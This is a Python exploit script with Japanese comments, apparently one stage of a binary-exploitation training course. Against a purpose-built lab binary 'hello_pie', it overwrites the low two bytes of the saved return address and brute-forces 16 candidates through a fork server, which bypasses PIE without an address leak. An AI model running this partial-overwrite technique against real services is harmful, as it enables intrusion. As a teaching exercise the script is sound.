"""PIE の下位 2 バイトだけ書き換えて戻り先を win に向ける（x64）。aarch64 の Lv18 と対（exploit_pie.py の段階）。

題材は `hello_pie`（既定の PIE + NX、canary なし、fork サーバ）。`vuln()` の `buf[64]` は
`rbp-0x40` なので保存 RIP は **buf+72**。ここを 2 バイトだけ差し替える。

着地先は `base + (元の戻り先 & ~0xffff) | 書いた下位16ビット` になる（上位ビットは元の
戻り先から引き継がれる）。元の戻り先も `win` も同じ 64KB 領域にあるので、**リーク無し**で
飛べる。ただし PIE のベースは 4KB 境界までしか揃わないことがあり、その場合は bits12-15 の
4 ビットが不明 → 16 通り。

しかもベースはプロセスごとに変わる。実測（ubuntu-26.04 ネイティブ）では 20 回で 11 通り
（注意: `qemu-x86_64` 越しではゲストの PIE ベースが固定されるため、総当たりしなくても同じ候補で当たる。
ネイティブ環境でこそ「16 通りを試す」必要性が現れる。付録 D.5 参照）。
起動し直しながら総当たりすると候補が毎回ずれるので、題材を **fork サーバ**にしてある。
子は親のベースを引き継ぐので、同じベースに対して 16 通りを順に試せる（外れた子は
SIGSEGV で死ぬだけで親は生きている）。

入力は「長さ 2 バイト（LE） + 本体」。判定は子の `win()` の出力（PWNED_PIE_X64）で、
子の `child ok` では判定しない（canary 検査より前に出るのと同じ理由で、攻撃前から出る）。
"""
from .common import *

from . import marker as stage_marker




BIN = "hello_pie"
OFF_RIP = 72                     # buf[64] + 保存 rbp[8]
# C 側の win()（hello_pie.c）が出す証拠文字列。verify_x64.sh が見る台帳の目印は stage_marker(18)。
WIN_OUTPUT = "PWNED_PIE_X64"




def measure_alignment(tries=10):
    """ベースの下位 16 ビットが何通りあるかを測る（fork が要る根拠）。"""
    lows = set()
    for _ in range(tries):
        io = spawn(BIN, no_aslr=False)
        b = base_of(io.pid, binary(BIN))
        io.close()
        if b is not None:
            lows.add(b & 0xFFFF)
    return sorted(lows)


def main():
    elf = ELF(binary(BIN), checksec=False)
    win_off = elf.symbols["win"]
    print(f"win のオフセット = {win_off:#x}（下位 16 ビット = {win_off & 0xFFFF:#06x}）")

    lows = measure_alignment()
    if lows:
        print(f"ベースの下位 16 ビット: {[hex(v) for v in lows]}（{len(lows)} 通り）")
        print("→ ベースはプロセスごとに変わるので、fork サーバで同じベースのまま候補を試す")
    else:
        # 計測は根拠の表示用でしかない（候補は fork サーバで総当たりするので不要）。
        # qemu 越しだと maps のパス表記が違って読めないことがあるので、落とさずに続ける。
        print("ベースを読めなかった（計測はスキップ。攻撃は fork サーバで成立する）")

    io = spawn(BIN, no_aslr=False)
    for cand in range(0, 0x10000, 0x1000):
        low16 = ((cand & 0xF000) + win_off) & 0xFFFF
        payload = b"A" * OFF_RIP + p16(low16)
        io.send(len(payload).to_bytes(2, "little") + payload)

        verdict, hit = None, False
        deadline = time.monotonic() + 10
        while time.monotonic() < deadline:
            line = io.recvline(timeout=1)
            if not line:
                continue
            if WIN_OUTPUT.encode() in line:
                hit = True
            if line.startswith((b"child signal", b"child exit")):
                verdict = line.strip().decode()
                break
        if verdict is None:
            # **応答が返らなかった候補は「当たり」に数えない。** 以前は `verdict=None` の
            # まま次の候補へ進んでいたので、前の候補の `child …` 行を次の候補の応答として
            # 読み、当たった候補番号の表示が1つずれる（T435）。
            print(f"  {cand:#06x}: 応答なし（時間切れ。当たりとは数えない）")
            continue
        print(f"  {cand:#06x}: {verdict}")
        if hit and "exit 0" in verdict:
            print(f"ベース下位 16 ビット = {cand:#06x} で当たり（fork でベースが固定）")
            io.close()
            print(stage_marker(18))
            return 0

    io.close()
    print("失敗: 16 通りとも外れた")
    return 1


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    try:
        rc = main()
    except SystemExit as e:
        rc = e.code if isinstance(e.code, int) else (0 if e.code is None else 1)
    if rc is None:            # 判定を返していない main は失敗扱い（以前は成功にしていた）
        log.failure("main() が成否を返していない（run() が判定できない）")
        return False
    if isinstance(rc, bool):  # True/False を返す段階（mprotect）
        return rc
    return rc == 0            # 0/1 を返す段階
